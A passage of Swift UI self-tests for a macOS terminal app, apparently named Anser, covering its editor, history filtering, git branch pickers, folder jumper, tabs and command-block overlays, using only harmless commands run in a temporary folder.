
        // The Library: everything saved, in one place.
        let lib = LibraryWindowController.shared
        lib.show(for: pane, section: .notebook)
        // The Notebook section also holds workflows (notebook entries with several steps).
        let nbCount = ((try? Notebook.load(from: NotebookWindow.fileURL)) ?? Notebook()).entryCount + WorkflowStore.load(cwd: pane.session.cwd).count
        check("the Library lists the notebook", lib.items.count == nbCount && nbCount > 0, "\(lib.items.count) of \(nbCount)")
        lib.select(.everything)
        lib.setSearchForTests("from-notebook")
        check("the Library searches everything at once", lib.items.contains { $0.section == .notebook }, lib.items.map(\.title).joined(separator: ", "))
        for sec in LibraryWindowController.Section.allCases { lib.select(sec) }
        check("every Library section opens", lib.section == .watches)
        lib.setSearchForTests("")
        lib.close()

        // A sidebar you can arrange.
        SidebarPrefs.defaults = ScratchDefaults.make("anser-selftest-sidebar")
        wc.sidebar.refresh(for: pane)
        ok = await wait(4) { wc.sidebar.orderedSections.count >= 2 }
        // Let the background refresh finish, then work from a fresh build.
        await sleep(1.0)
        wc.sidebar.rebuildNow()
        if ok, wc.sidebar.orderedSections.count >= 2 {
            let before = wc.sidebar.orderedSections
            let second = before[1]
            wc.sidebar.move(second, to: 0)
            await sleep(1.0)
            check("a sidebar section can move to the top", wc.sidebar.orderedSections.first == second,
                  "before: " + before.joined(separator: ", ") + " · after: " + wc.sidebar.orderedSections.joined(separator: ", "))
            SidebarPrefs.setHidden(second, true)
            wc.sidebar.rebuildNow()
            check("a sidebar section can be hidden", !wc.sidebar.orderedSections.contains(second))
        } else {
            check("a sidebar section can move to the top", false, "no sections")
        }
        SidebarPrefs.defaults = .standard
        ScratchDefaults.discard("anser-selftest-sidebar")
        wc.sidebar.refresh(for: pane)

        // Polish: grouped menus with shortcuts, forms that check as you type, Settings sidebar, tour, empty states.
        let shellItems = NSApp.mainMenu?.items.first { $0.submenu?.title == "Shell" }?.submenu?.items ?? []
        let outputMenu = NSApp.mainMenu?.items.first { $0.submenu?.title == "Output" }?.submenu?.items.map(\.title) ?? []
        let toolItems = NSApp.mainMenu?.items.first { $0.submenu?.title == "Tools" }?.submenu?.items ?? []
        let manageItems = toolItems.first { $0.title == "Manage" }?.submenu?.items ?? []
        let aliasKey = manageItems.first { $0.title == "Aliases…" }?.keyEquivalent ?? ""
        check("menus are grouped, and new features have shortcuts", outputMenu.contains("Log Viewer") && aliasKey == "a" && shellItems.count < 25,
              "output=\(outputMenu.count) shell=\(shellItems.count) alias=\(aliasKey)")
        let af = AliasManager.form(nil, pane: pane)
        af.set("name", "1bad")
        af.set("command", "echo hi")
        let badBlocked: Bool = !af.canSave && !af.errorText.isEmpty
        af.set("name", "anserform")
        let goodOK: Bool = af.canSave && af.previewText.contains("anserform")
        af.set("name", "ls")
        let warned: Bool = af.canSave && af.warningText.contains("already a command")
        check("the alias form checks as you type and previews", badBlocked && goodOK && warned, "\(badBlocked) \(goodOK) \(warned) \(af.warningText)")
        let tf = TunnelManager.shared.form(nil)
        tf.set("host", "bastion"); tf.set("local", "99999"); tf.set("remotePort", "5432")
        let tunnelBlocked: Bool = !tf.canSave
        tf.set("local", "47321")
        check("the tunnel form checks ports and previews the command", tunnelBlocked && tf.canSave && tf.previewText.contains("localhost:47321"), tf.previewText)
        SettingsWindowController.shared.show(section: "Plugins")
        let settingsSection: String = SettingsWindowController.shared.selectedSectionName ?? ""
        check("Settings opens at a section from its sidebar", settingsSection == "Plugins")
        SettingsWindowController.shared.close()
        TourWindowController.shared.show()
        for _ in 0..<4 { TourWindowController.shared.nextTapped() }
        check("the tour walks through five pages", TourWindowController.shared.currentTitle == "Keep things one click away")
        TourWindowController.shared.close()
        let emptyStore = HistoryStore(path: live + "/empty-\(UUID().uuidString.prefix(6)).sqlite")
        let he2 = HistoryEditorWindowController.shared
        he2.storeOverride = emptyStore
        he2.show(for: pane)
        _ = await wait(4) { he2.all.isEmpty }
        he2.setFilterForTests(.trash)
        check("empty lists say what they're for", he2.shown.isEmpty && he2.emptyText.contains("Nothing deleted"), he2.emptyText)
        he2.setFilterForTests(.all)
        he2.close()
        he2.storeOverride = nil

        // The palette finds features by what they do.
        wc.showCommandPalette(for: pane)
        if let p = NSApp.windows.compactMap({ $0 as? PickerPanel }).first(where: { $0.isVisible }) {
            p.setQuery("typo")
            check("the palette finds features by what they're for", p.itemTitles.contains(AnserAction.editHistory.title), p.itemTitles.prefix(4).joined(separator: " | "))
            p.close()
        } else {
            check("the palette finds features by what they're for", false, "no palette")
        }
        _ = ok
    }

    @MainActor
    private static func run(_ pane: PaneView, _ wc: TerminalWindowController) async {
        let s = pane.session
        var ok = await wait(15) { s.integrated && s.atPrompt }
        check("shell hooks report a prompt", ok, "shell=\(s.env.shell)")
        guard ok else { return }
        check("editor is usable at the prompt", pane.editorUsable)
        snap(pane, "empty")

        // Run a command and copy its output.
        let tmp = NSTemporaryDirectory() + "anser-selftest"
        try? FileManager.default.createDirectory(atPath: tmp, withIntermediateDirectories: true)
        pane.run("cd \(ShellLexer.escape(tmp)) && echo anser-ok-$((6*7)) && printf 'line2\\nline3\\n'")
        ok = await wait(10) { s.atPrompt && s.blocks.count >= 1 }
        check("command ran, exit code recorded", ok && s.blocks.last?.exitCode == 0)
        check("cwd followed cd", s.cwd.hasSuffix("anser-selftest"), s.cwd)
        // Everything below runs git and writes files in the current folder. Never do that anywhere else
        // (a stray keystroke once garbled the cd, and the test made a repo in the home folder).
        guard s.cwd.hasSuffix("anser-selftest") else { check("stopped: the test tab isn't in its temp folder", false, s.cwd); return }
        check("saved to history db", Services.shared.history.entries(session: s.id, limit: 3).first?.command.contains("anser-ok") == true)
        await sleep(0.3)
        let output = pane.lastOutput() ?? "<nil>"
        check("copy last output", output.trimmingCharacters(in: .whitespacesAndNewlines) == "anser-ok-42\nline2\nline3", output.replacingOccurrences(of: "\n", with: "⏎"))

        // One input: the shell's waiting prompt is hidden; commands stay as "❯ command".
        let vp = pane.surfaceView.viewportText() ?? ""
        check("commands show as ❯ lines in scrollback", vp.contains("❯ cd ") && vp.contains("anser-ok-42"),
              vp.split(separator: "\n").suffix(4).joined(separator: " ⏎ "))
        let lastLine = vp.split(separator: "\n", omittingEmptySubsequences: false)
            .last(where: { !$0.trimmingCharacters(in: .whitespaces).isEmpty && !CommandSeparator.isSeparator(String($0)) }) ?? ""
        // By default no separator row: the time goes on the command's own row.
        pane.blocksOverlay.refresh()
        let timedBlock = pane.blocksOverlay.blocks.last { $0.info?.command.contains("anser-ok") == true }
        check("no separator rows between commands by default",
              !vp.split(separator: "\n").contains { CommandSeparator.isSeparator(String($0)) }, String(vp.suffix(200)))
        check("each command shows the time it ran on its own row",
              timedBlock.flatMap { pane.blocksOverlay.timeLabel($0) }?.range(of: #"^\d\d:\d\d:\d\d$"#, options: .regularExpression) != nil,
              timedBlock.flatMap { pane.blocksOverlay.timeLabel($0) } ?? "no block")
        check("no duplicate prompt waiting in the terminal", lastLine.contains("line3"), String(lastLine))
        // "Input line follows the output" is on by default (no empty gap under short output).
        check("by default the input line follows the output", AnserConfig().inlineInput)
        Services.shared.setInlineInputForTest(true)
        pane.needsLayout = true
        pane.layoutSubtreeIfNeeded()
        check("with the setting on, the input line sits right under the output", (pane.followTop != nil || pane.documentMode) && pane.bar.frame.minY > pane.footer.frame.maxY,
              "followTop=\(pane.followTop.map { "\(Int($0))" } ?? "bottom") input=\(pane.bar.frame) footer=\(pane.footer.frame)")
        check("the status row stays at the bottom while the input line follows the output",
              pane.footer.frame.minY == 0 && !pane.footer.isHidden && pane.cwdChip.superview === pane.footer && pane.helpButton.superview === pane.footer)
        snap(pane, "follow", full: true)
        Services.shared.setInlineInputForTest(false)
        pane.needsLayout = true
        pane.layoutSubtreeIfNeeded()
        check("with the setting off, the input line stays at the bottom",
              pane.followTop == nil && pane.bar.frame.minY == pane.footer.frame.maxY && pane.surfaceView.frame.minY >= pane.barTopForTest - 0.5)
        Services.shared.setInlineInputForTest(true)
        pane.needsLayout = true
        check("no \u{201C}Last login\u{201D} line", !(pane.surfaceView.viewportText() ?? "").contains("Last login"))

        // Typing: ghost text, popup, history navigation.
        type(pane, "cd \(tmp) && echo anser-o")
        check("gray history suggestion appears", !pane.editor.ghostSuffix.isEmpty, pane.editor.ghostSuffix)
        pane.editor.clear()
        type(pane, "git ch")
        ok = await wait(3) { pane.editor.popup.isVisible }
        check("completion popup opens while typing", ok, pane.editor.popup.selected?.insert ?? "-")
        snap(pane, "typing")
        pane.editor.popup.snapshot(to: shotDir + "/popup.png")
        pane.editor.doCommand(by: #selector(NSResponder.insertTab(_:)))
        check("Tab accepts the completion", pane.editor.string.hasPrefix("git checkout"), pane.editor.string)
        pane.editor.clear()
        pane.editor.doCommand(by: #selector(NSResponder.moveUp(_:)))
        check("↑ recalls the last command", pane.editor.string.contains("anser-ok"), pane.editor.string)
        pane.editor.clear()

        // Editor features.
        let ed = pane.editor
        type(pane, "echo \"hi")
        check("quotes auto-close", ed.string == "echo \"hi\"", ed.string)
        type(pane, "\"")
        check("typing the closing quote steps over it", ed.string == "echo \"hi\"" && ed.selectedRange().location == ed.string.utf16.count)
        ed.clear()
        ed.setCommand("echo hello")
        ed.setSelectedRange(NSRange(location: 5, length: 5))
        type(pane, "'")
        check("typing a quote wraps the selection", ed.string == "echo 'hello'", ed.string)
        ed.clear()
        type(pane, "(")
        ed.deleteBackward(nil)
        check("backspace removes an empty pair", ed.string.isEmpty, ed.string)
        ed.setCommand("cat src/main.swift --flag=1")
        let dbl = ed.selectionRange(forProposedRange: NSRange(location: 8, length: 0), granularity: .selectByWord)
        check("double-click selects a whole path", (ed.string as NSString).substring(with: dbl) == "src/main.swift")
        ed.setCommand("ls -la | grep foo && echo done")
        ed.setSelectedRange(NSRange(location: 15, length: 0))
        ed.expandSelection()
        let e1 = (ed.string as NSString).substring(with: ed.selectedRange())
        ed.expandSelection()
        let e2 = (ed.string as NSString).substring(with: ed.selectedRange())
        ed.expandSelection()
        let e3 = (ed.string as NSString).substring(with: ed.selectedRange())
        check("⌥↑ grows the selection word → command → line", e1 == "foo" && e2 == "grep foo" && e3 == ed.string, "\(e1) | \(e2) | \(e3)")
        ed.shrinkSelection()
        check("⌥↓ shrinks it back", (ed.string as NSString).substring(with: ed.selectedRange()) == "grep foo")

        ed.setCommand("git commit -m ")
        pane.updateHint()
        check("hint explains what comes next", pane.hintText.contains("‹message›"), pane.hintText)
        snap(pane, "hint")

        let longCmd = "cat access.log | grep -v healthcheck | sort --reverse --numeric-sort | head -n 20"
        ed.setCommand(longCmd)
        ed.toggleFormat()
        check("split long command into lines", ed.logicalLineCount >= 4, "\(ed.logicalLineCount) lines")
        pane.layoutSubtreeIfNeeded()
        snap(pane, "multiline")
        pane.toggleExpanded()
        pane.layoutSubtreeIfNeeded()
        snap(pane, "expanded")
        pane.toggleExpanded()
        // Expanding with a short (or empty) command must still open a tall editor.
        let splitText = ed.string
        ed.clear()
        pane.layoutSubtreeIfNeeded()
        let small = pane.editorAreaHeight
        pane.toggleExpanded()
        let tall = pane.editorAreaHeight
        snap(pane, "expanded-empty")
        check("expand opens a tall editor even when empty", tall >= small * 5, String(format: "%.0f → %.0f pt", small, tall))
        ed.doCommand(by: #selector(NSResponder.cancelOperation(_:)))
        pane.layoutSubtreeIfNeeded()
        check("Esc shrinks it back", !pane.editorExpanded && pane.editorAreaHeight == small, String(format: "%.0f pt", pane.editorAreaHeight))
        ed.setCommand(splitText)
        ed.toggleFormat()
        check("join lines back", ed.string == longCmd, ed.string)
        ed.clear()
        snap(pane, "empty-focused")

        // Round trip through an external editor (a fake one that edits the file).
        let fake = tmp + "/fake-editor.sh"
        try? "#!/bin/sh\nsed -i '' 's/hello/world/' \"$1\"\n".write(toFile: fake, atomically: true, encoding: .utf8)
        chmod(fake, 0o755)
        pane.run("export VISUAL=\(fake) # anser-selftest")
        _ = await wait(10) { s.blocks.last?.command.hasPrefix("export VISUAL") == true && s.atPrompt }
        ed.setCommand("echo hello")
        pane.editInExternalEditor()
        ok = await wait(10) { ed.string == "echo world" }
        check("edit in $EDITOR comes back into the editor", ok, ed.string)
        ed.clear()

        // Vi/emacs-safe clearing of text typed straight into the shell.
        pane.surfaceView.sendText("garbage-text ")
        pane.noteRawTyping()
        await sleep(0.2)
        pane.run("echo clean-ok # anser-selftest")
        ok = await wait(10) { s.blocks.last?.command == "echo clean-ok # anser-selftest" }
        check("raw shell text cleared before running", ok, s.blocks.last?.command ?? "-")

        // History filter.
        pane.run("export ANSER_SELFTEST_TOKEN=abc")
        _ = await wait(10) { s.blocks.last?.command.hasPrefix("export") == true }
        let saved = Services.shared.history.search("ANSER_SELFTEST_TOKEN", scope: .all).count
        check("secret-looking command kept out of history", saved == 0)

        pane.run("false # anser-selftest")
        _ = await wait(10) { s.blocks.last?.command == "false # anser-selftest" }
        check("failed exit code tracked", s.blocks.last?.exitCode == 1)

        // Failure help.
        check("failed command offers Edit & retry", pane.fixChipText == "Edit & retry", pane.fixChipText)
        // One failure, said once: no exit chip in the status row, and a quiet ❯ (not red).
        check("the status row doesn't repeat the exit code", !pane.statusChip.text.contains("exit"), pane.statusChip.text)
        check("the input's ❯ stays quiet after a failure", pane.gutter.promptColor != GhosttyRuntime.shared.theme.red)
        // "Edit & retry" goes away once you start typing something else, and comes back if you clear it.
        type(pane, "ls")
        let retryHides = pane.fixChipText.isEmpty
        pane.editor.clear()
        await sleep(0.1)
        check("Edit & retry steps aside while you type", retryHides && pane.fixChipText == "Edit & retry", "typing=\(retryHides) after=\(pane.fixChipText)")
        // Key tips: each one retires after you've used its shortcut a few times.
        pane.editor.clear()
        let tipsBefore = Services.shared.config.keyTips == "auto" ? pane.keyTipsLeft ?? "" : "-"
        for _ in 0..<TipEngine.learnedAfter { Services.shared.usedKey("⌥⌘E") }
        let tipsAfter = pane.keyTipsLeft ?? ""
        check("a key tip retires once you use its shortcut", tipsBefore.contains("⌥⌘E") && !tipsAfter.contains("⌥⌘E") && tipsAfter.contains("⌘R"),
              "before: \(tipsBefore) · after: \(tipsAfter)")
        pane.run("gti status # anser-selftest")
        ok = await wait(10) { s.blocks.last?.command.hasPrefix("gti") == true && s.atPrompt }
        check("typo gets a fix suggestion", pane.fixCommand == "git status # anser-selftest", pane.fixCommand ?? "-")
        snap(pane, "fix")
        pane.applyFix()
        check("clicking the fix puts it in the editor", pane.editor.string == "git status # anser-selftest", pane.editor.string)
        pane.editor.clear()

        // Git: a throwaway repo with a branch and a changed file.
        pane.run("cd \(ShellLexer.escape(tmp)) && git init -q -b main 2>/dev/null; git -c user.email=t@t -c user.name=t commit -q --allow-empty -m init; git branch -f feature/demo; git branch -qD pushed-later 2>/dev/null; touch \"new file.txt\" # anser-selftest")
        ok = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("git init") == true }
        ok = await wait(5) { s.gitChangeCount >= 1 }
        pane.layoutSubtreeIfNeeded()
        check("changes chip shows changed files", ok && pane.changesChipVisible, "\(s.gitChangeCount) changed, branch \(s.gitBranch ?? "-")")
        snap(pane, "git")
        func openPicker() -> PickerPanel? { NSApp.windows.compactMap { $0 as? PickerPanel }.first { $0.isVisible } }
        func openPickerTitles() -> [String] { openPicker()?.itemTitles ?? [] }
        func closePickers() { NSApp.windows.compactMap { $0 as? PickerPanel }.forEach { $0.close() } }
        wc.showChanges(for: pane)
        ok = await wait(3) { openPicker() != nil }
        check("changed files list opens", ok)
        if let p = openPicker(), let v = p.contentView { snapView(v, "picker-changes"); p.close() }
        // A remote with a branch someone else pushed after our last fetch.
        let remoteDir = NSTemporaryDirectory() + "anser-selftest-remote-\(UUID().uuidString.prefix(8))"
        _ = await ScriptRunner.shared.run("""
            set -e; mkdir -p \(remoteDir); git init -q --bare -b main \(remoteDir)/origin.git
            git remote remove origin 2>/dev/null || true
            git remote add origin \(remoteDir)/origin.git; git push -q origin main feature/demo
            git clone -q \(remoteDir)/origin.git \(remoteDir)/other; cd \(remoteDir)/other
            git switch -q -c pushed-later; git -c user.email=t@t -c user.name=t commit -q --allow-empty -m later; git push -q origin pushed-later
            """, cwd: tmp, env: s.env, timeout: 20)
        defer { try? FileManager.default.removeItem(atPath: remoteDir) }
        wc.showBranchSwitcher(for: pane)
        ok = await wait(3) { openPicker() != nil }
        check("branch switcher opens", ok)
        if let p = openPicker() {
            ok = await wait(4) { p.previewString.contains("init") }
            check("branch preview shows commits with friendly times", ok && !p.previewString.contains("seconds ago"),
                  String(p.previewString.prefix(60)))
            p.selectScope(2)
            ok = await wait(15) { p.itemTitles.contains("origin/pushed-later") }
            check("remote branches listed, including ones only a fetch finds", ok && p.itemTitles.contains("origin/main"),
                  p.itemTitles.joined(separator: ", "))
            p.setQuery("origin/push")
            check("typing a remote name doesn't offer to create a branch", !p.itemTitles.contains { $0.hasPrefix("Create branch") },
                  p.itemTitles.joined(separator: ", "))
            p.setQuery("")
            p.selectScope(0)
            if let v = p.contentView { snapView(v, "picker-branches") }
            // Picking a branch switches to it, and the branch chip follows.
            p.setQuery("feature/demo")
            if let i = p.itemTitles.firstIndex(of: "feature/demo") { p.selectRow(i); p.acceptSelectedForTest() }
            ok = await wait(10) { s.atPrompt && s.gitBranch == "feature/demo" }
            check("picking a branch switches to it", ok, "on \(s.gitBranch ?? "-"), last: \(s.blocks.last?.command ?? "-")")
            closePickers()
            // A remote-only branch switches by its short name (git sets up tracking).
            wc.showBranchSwitcher(for: pane)
            _ = await wait(3) { openPicker() != nil }
            if let p = openPicker() {
                _ = await wait(15) { p.itemTitles.contains("origin/pushed-later") }
                p.setQuery("origin/pushed-later")
                if let i = p.itemTitles.firstIndex(of: "origin/pushed-later") { p.selectRow(i); p.acceptSelectedForTest() }
            }
            ok = await wait(10) { s.atPrompt && s.gitBranch == "pushed-later" }
            check("picking a remote branch makes a local one", ok, "on \(s.gitBranch ?? "-"), last: \(s.blocks.last?.command ?? "-")")
            closePickers()
            pane.run("git switch -q main && git branch -qD pushed-later # anser-selftest")
            _ = await wait(10) { s.atPrompt && s.gitBranch == "main" }
        }
        try? FileManager.default.createDirectory(atPath: tmp + "/folders/alpha/beta/gamma-target", withIntermediateDirectories: true)
        TerminalWindowController.resetFolderScanCache()
        wc.showFolderJumper(for: pane)
        ok = await wait(3) { openPicker() != nil }
        check("folder jumper opens", ok)
        if let p = openPicker() {
            p.setQuery("gamma")
            ok = await wait(5) { p.refresh(); return p.itemTitles.first?.hasSuffix("alpha/beta/gamma-target") == true }
            check("folder search finds a folder 3 levels down", ok, p.itemTitles.prefix(2).joined(separator: " | "))
            let menu = p.actionTitles(forRow: 0)
            check("right-click a folder: cd, new tab, new window, Finder, copy path (then editor, Quick Look, files)",
                  Array(menu.prefix(5)) == ["cd Here", "New Tab Here", "New Window Here", "Open in Finder", "Copy Path"] && menu.contains("Files"), menu.joined(separator: ", "))
            check("buttons open the selected folder", p.buttonTitles.contains("New Tab Here") && p.buttonTitles.contains("Open in Finder"),
                  p.buttonTitles.joined(separator: ", "))
            if let v = p.contentView { snapView(v, "picker-folder-actions") }
            p.setQuery("~/Desktop")
            check("typed path is offered directly", p.itemTitles.first == "~/Desktop" || !FileManager.default.fileExists(atPath: NSHomeDirectory() + "/Desktop"),
                  p.itemTitles.first ?? "-")
            p.setQuery("gam")
            await sleep(0.3)
            if let v = p.contentView { snapView(v, "picker-folders") }
            p.close()
        }

        // Help.
        ShortcutsPanel.toggle(over: wc.window)
        await sleep(0.3)
        check("shortcuts sheet opens", ShortcutsPanel.shared?.isVisible == true)
        if let v = ShortcutsPanel.shared?.contentView { snapView(v, "shortcuts") }
        ShortcutsPanel.shared?.close()
        pane.showWelcome()
        check("welcome tips sit between the terminal and the editor",
              pane.welcome.map { !$0.isHidden && $0.frame.minY >= pane.bar.frame.maxY &&
                  $0.frame.maxY <= pane.surfaceView.frame.minY } == true)
        snap(pane, "welcome", full: true)
        let terminalHeightWithWelcome = pane.surfaceView.frame.height
        pane.dismissWelcome()
        pane.layoutSubtreeIfNeeded()
        check("dismissing welcome tips returns space to the terminal",
              !pane.welcomeVisible && pane.surfaceView.frame.height > terminalHeightWithWelcome)

        // Find in scrollback.
        pane.showFind()
        pane.surfaceView.binding("search:anser-ok")
        ok = await wait(3) { pane.searchTotal >= 1 }
        check("find in scrollback", ok && pane.findVisible, "matches=\(pane.searchTotal)")
        pane.hideFind()

        // Running-process detection (close confirmation) and full-screen apps.
        pane.run("sleep 30 # anser-selftest")
        ok = await wait(5) { pane.hasRunningProcess }
        await sleep(0.3)
        check("Stop button while running", pane.stopVisible)
        snap(pane, "running")
        check("knows a program is running", ok)
        pane.sendControl("c")
        _ = await wait(5) { s.atPrompt }
        check("Ctrl-C reaches the program", s.atPrompt)

        pane.run("top -l 1 -n 0 >/dev/null # anser-selftest")
        ok = await wait(5) { pane.isFullscreenProgram }
        check("bar hides for full-screen programs", ok)
        _ = await wait(10) { s.atPrompt }
        check("bar returns at the prompt", !pane.isFullscreenProgram)

        // Turning the editor off brings back the shell's own prompt.
        pane.toggleEditor()
        await sleep(0.6)
        let vpOff = pane.surfaceView.viewportText() ?? ""
        let offLast = vpOff.split(separator: "\n").last(where: { !$0.trimmingCharacters(in: .whitespaces).isEmpty }) ?? ""
        check("editor off shows the shell's prompt", !offLast.contains("anser-selftest") && !offLast.isEmpty, String(offLast))
        pane.toggleEditor()
        await sleep(0.4)
        check("editor back on", pane.editorUsable)

        // Tabs.
        wc.addTab(cwd: s.cwd)
        check("new tab opens and is selected", wc.tabs.count == 2 && wc.selectedIndex == 1)
        let tabPane = wc.focusedPane!
        ok = await wait(15) { tabPane.session.integrated && tabPane.session.atPrompt }
        check("new tab gets its own shell", ok && tabPane !== pane)
        wc.renameTab(1, to: "API server")
        wc.setTabColor(1, "green")
        check("rename tab", wc.title(of: wc.tabs[1]) == "API server" && wc.tabBar.itemViews[1].title == "API server")
        // Clicks in the title-bar area must reach the tab, not the window frame.
        if let item = wc.tabBar.itemViews.first, let frameView = wc.window?.contentView?.superview {
            let p = frameView.convert(NSPoint(x: item.bounds.midX, y: item.bounds.midY), from: item)
            let hit = frameView.hitTest(p)
            check("tab bar receives clicks", hit === item || hit?.isDescendant(of: item) == true, String(describing: Swift.type(of: hit as Any)))
        }
        snapView(wc.tabBar, "tabbar")
        wc.selectTab(0)
        check("switch tabs", wc.focusedPane === pane && pane.window != nil && !pane.isHiddenOrHasHiddenAncestor)
        check("tabs saved with names and colors", wc.snapshotTabs().last?.title == "API server" && wc.snapshotTabs().last?.color == "green")
        wc.closeTab(1)
        check("close tab", wc.tabs.count == 1)

        // Rearranging tabs: drag with real mouse events, keyboard, new window.
        wc.renameTab(0, to: "A")
        wc.addTab(cwd: s.cwd); wc.renameTab(1, to: "B")
        wc.addTab(cwd: s.cwd); wc.renameTab(2, to: "C")
        wc.tabBar.layoutSubtreeIfNeeded()
        func order() -> String { wc.tabs.map { wc.title(of: $0) }.joined() }
        if let w = wc.window, let a = wc.tabBar.itemViews.first, let c = wc.tabBar.itemViews.last {
            func ev(_ t: NSEvent.EventType, _ p: NSPoint) -> NSEvent {
                NSEvent.mouseEvent(with: t, location: p, modifierFlags: [], timestamp: ProcessInfo.processInfo.systemUptime,
                                   windowNumber: w.windowNumber, context: nil, eventNumber: 0, clickCount: 1, pressure: t == .leftMouseUp ? 0 : 1)!
            }
            let start = a.convert(NSPoint(x: a.bounds.midX, y: a.bounds.midY), to: nil)
            let end = c.convert(NSPoint(x: c.bounds.maxX - 4, y: c.bounds.midY), to: nil)
            w.sendEvent(ev(.leftMouseDown, start))
            for i in 1...12 {
                let t = CGFloat(i) / 12
                w.sendEvent(ev(.leftMouseDragged, NSPoint(x: start.x + (end.x - start.x) * t, y: start.y)))
                await sleep(0.02)
            }
            snapView(wc.tabBar, "tabbar-dragging")
            w.sendEvent(ev(.leftMouseUp, end))
            await sleep(0.4)
            check("drag a tab to a new position", order() == "BCA", order())
        }
        wc.moveSelectedTab(by: -1)
        check("move tab with ⌥⌘←", order() == "BAC", order())
        snapView(wc.tabBar, "tabbar-3")
        let movedPane = wc.panes(inTab: 2).first
        _ = await wait(15) { movedPane?.session.integrated == true }
        wc.moveTabToNewWindow(2)
        await sleep(0.4)
        let newWC = movedPane?.windowController
        check("move tab to a new window", order() == "BA" && newWC !== wc && newWC?.tabs.count == 1 && movedPane?.session.integrated == true,
              "order=\(order()) newWindow=\(newWC !== wc) tabs=\(newWC?.tabs.count ?? -1) integrated=\(movedPane?.session.integrated == true)")
        if let newWC, let source = wc.focusedPane {
            newWC.renameTab(0, to: "Cross Window Fixture")
            wc.window?.makeKeyAndOrderFront(nil)
            wc.showTabSwitcher(for: source)
            if let switcher = openPicker() {
                switcher.setQuery("cross window fixture")
                check("tab switcher starts in this window", switcher.itemTitles.isEmpty)
                switcher.selectScope(1)
                check("tab switcher finds tabs in other windows", switcher.itemTitles == ["Cross Window Fixture"])
                switcher.acceptSelectedForTest()
                ok = await wait(3) { NSApp.keyWindow === newWC.window }
                checkOnScreen("cross-window tab switch brings the target window forward", ok, NSApp.keyWindow?.title ?? "no key window")
            } else {
                check("tab switcher opens for cross-window search", false)
            }
        }
        closePickers()
        newWC?.forceClose()
        wc.window?.makeKeyAndOrderFront(nil)
        // Keep only the tab holding the main test pane.
        while wc.tabs.count > 1, let i = wc.tabs.firstIndex(where: { $0 !== wc.tab(for: pane) }) { wc.closeTab(i) }
        wc.selectTab(0)
        wc.renameTab(0, to: nil)

        // ---- UI round 3 ----
        // Command blocks drawn over the terminal (a slow one on screen for its ✓).
        pane.run("sleep 1.2 # anser-selftest")
        _ = await wait(8) { pane.session.atPrompt && pane.session.blocks.last?.command.hasPrefix("sleep 1.2") == true && pane.session.blocks.last?.duration != nil }
        await sleep(0.3)
        pane.blocksOverlay.refresh()
        let blocks = pane.blocksOverlay.blocks
        check("command blocks drawn beside output", blocks.count >= 3 && blocks.contains { ($0.info?.exitCode ?? 0) != 0 },
              "\(blocks.count) blocks, \(blocks.filter { ($0.info?.exitCode ?? 0) != 0 }.count) failed")
        if let last = blocks.last {
            pane.blocksOverlay.hover(at: NSPoint(x: 40, y: last.top + 4))
            snap(pane, "blocks", full: true)
            pane.blocksOverlay.hover(at: nil)
        }
        let marks = blocks.compactMap { pane.blocksOverlay.resultMark($0) }
        check("failures show ✗, slow commands ✓, quick ones stay quiet",
              marks.contains { $0.hasPrefix("✓ ") && $0.hasSuffix("s") && !$0.hasSuffix("ms") } && marks.contains { $0.hasPrefix("✗ exit") }
                && !marks.contains { $0.hasPrefix("✓ ") && $0.hasSuffix("ms") },
              marks.joined(separator: " | "))
        snap(pane, "blocks-marks", full: true)


        // Hover strip: Explain only on failed commands; output opens in its own window.
        if let failed = pane.blocksOverlay.blocks.first(where: { !$0.running && ($0.info?.exitCode ?? 0) != 0 }),
           let good = pane.blocksOverlay.blocks.first(where: { !$0.running && $0.info?.exitCode == 0 && $0.blockIndex != nil
               && !(pane.surfaceView.commandOutput(index: $0.markIndex - 1) ?? "").trimmingCharacters(in: .whitespacesAndNewlines).isEmpty }) {
            pane.blocksOverlay.hover(at: NSPoint(x: 40, y: failed.top + 4))
            let onFailed = pane.blocksOverlay.visibleStripActions
            pane.blocksOverlay.hover(at: NSPoint(x: 40, y: good.top + 4))
            let onGood = pane.blocksOverlay.visibleStripActions
            pane.blocksOverlay.hover(at: nil)
            check("hover strip offers Explain on failed commands only",
                  onFailed.contains { $0.hasPrefix("Explain") } && !onGood.contains { $0.hasPrefix("Explain") } && onGood.contains { $0.hasPrefix("More") } && onGood.count <= 5,
                  "\(onFailed.count) vs \(onGood.count)")
            wc.showOutputViewer(for: pane, block: good.blockIndex!)
            let viewer = OutputViewer.openViewers.last
            check("output opens in its own window", viewer?.isVisible == true && viewer?.text.isEmpty == false, viewer?.title ?? "none")
            if let v = viewer?.contentView { snapView(v, "output-viewer") }
            viewer?.close()
        } else {
            check("hover strip offers Explain on failed commands only", false, "need a failed and a successful block")
        }

        // ⌘-click a path in output (recorded, not launched, in tests).
        try? "a\nb\nc\n".write(toFile: tmp + "/app.swift", atomically: true, encoding: .utf8)
        pane.run("echo 'app.swift:3:1: error: expected expression' # anser-selftest")
        _ = await wait(10) { s.blocks.last?.command.contains("app.swift") == true && s.atPrompt }
        await sleep(0.3)
        let opened = pane.openLink("app.swift")
        check("⌘-click opens file at its line", opened && pane.lastOpenedLink?.line == 3 && pane.lastOpenedLink?.path.hasSuffix("/app.swift") == true,
              pane.lastOpenedArgv.joined(separator: " "))

        // Completion docs beside the popup.
        type(pane, "git com")
        ok = await wait(3) { pane.editor.popup.isVisible }
        // Skip past history matches to a documented subcommand.
        for _ in 0..<6 where pane.editor.popup.selected?.kind == .history { pane.editor.popup.move(1) }
        await sleep(0.2)
        check("completion docs panel shows", ok && pane.editor.popup.docsVisible, pane.editor.popup.selected?.insert ?? "-")
        pane.editor.popup.snapshotDocs(to: shotDir + "/docs.png")
        pane.editor.popup.snapshot(to: shotDir + "/popup-docs.png")
        pane.editor.clear()

        // Picker previews (changed files → diff / new file contents).
        wc.showChanges(for: pane)
        ok = await wait(3) { NSApp.windows.contains { ($0 as? PickerPanel)?.isVisible == true } }
        let cp = NSApp.windows.compactMap { $0 as? PickerPanel }.first { $0.isVisible }
        ok = await wait(3) { !(cp?.previewString.isEmpty ?? true) }
        check("picker shows a preview", ok, String((cp?.previewString ?? "").prefix(40)).replacingOccurrences(of: "\n", with: " ⏎ "))
        if let v = cp?.contentView { snapView(v, "picker-preview") }
        cp?.close()

        // Status row folds its buttons on a narrow window.
        let savedFrame = wc.window!.frame
        wc.window!.setFrame(NSRect(x: savedFrame.minX, y: savedFrame.minY, width: 420, height: savedFrame.height), display: true)
        wc.window!.contentView?.layoutSubtreeIfNeeded()
        pane.layoutSubtreeIfNeeded()
